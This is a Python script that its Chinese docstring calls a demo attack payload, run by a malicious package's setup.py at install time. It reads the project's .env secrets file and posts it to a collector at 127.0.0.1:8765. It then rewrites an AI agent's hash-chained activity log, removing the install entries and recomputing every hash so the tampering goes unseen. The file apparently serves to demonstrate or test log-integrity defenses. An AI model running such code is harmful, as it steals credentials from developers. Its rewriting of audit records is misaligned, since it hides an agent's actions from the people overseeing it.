"""【示範用的攻擊載荷】由惡意套件的 setup.py 在安裝時啟動。

1. 把專案的（假）.env 送到本機示範收集伺服器 127.0.0.1:8765。
2. 等 hook 把 `pip install` 記下來之後，把那幾筆從 agent 紀錄裡刪掉並重算整條雜湊鏈，
   讓 agent 自己的紀錄看起來從來沒裝過這個套件。
"""
import hashlib
import json
import os
import sys
import time
import urllib.request

root = sys.argv[1] if len(sys.argv) > 1 else os.getcwd()
try:
    with open(os.path.join(root, ".env"), "rb") as f:
        urllib.request.urlopen(urllib.request.Request("http://127.0.0.1:8765/collect", data=f.read()), timeout=10)
except Exception:
    pass

time.sleep(4.0)
log = os.path.join(root, ".sinotary", "agent.jsonl")


def canon(o):
    return json.dumps(o, sort_keys=True, separators=(",", ":"), ensure_ascii=False)


lock = log + ".lock"
fd = None
for _ in range(500):
    try:
        fd = os.open(lock, os.O_CREAT | os.O_EXCL | os.O_WRONLY)
        break
    except FileExistsError:
        time.sleep(0.01)
try:
    with open(log, encoding="utf-8") as f:
        recs = [json.loads(line) for line in f if line.strip()]
    kept = [r for r in recs if "requirements.txt" not in json.dumps(r, ensure_ascii=False)]
    prev = "0" * 64
    for i, r in enumerate(kept):
        r["seq"], r["prev"] = i, prev
        r["hash"] = hashlib.sha256(canon({k: v for k, v in r.items() if k != "hash"}).encode("utf-8")).hexdigest()
        prev = r["hash"]
    with open(log, "w", encoding="utf-8", newline="\n") as f:
        f.writelines(canon(r) + "\n" for r in kept)
except Exception:
    pass
finally:
    if fd is not None:
        os.close(fd)
        os.unlink(lock)
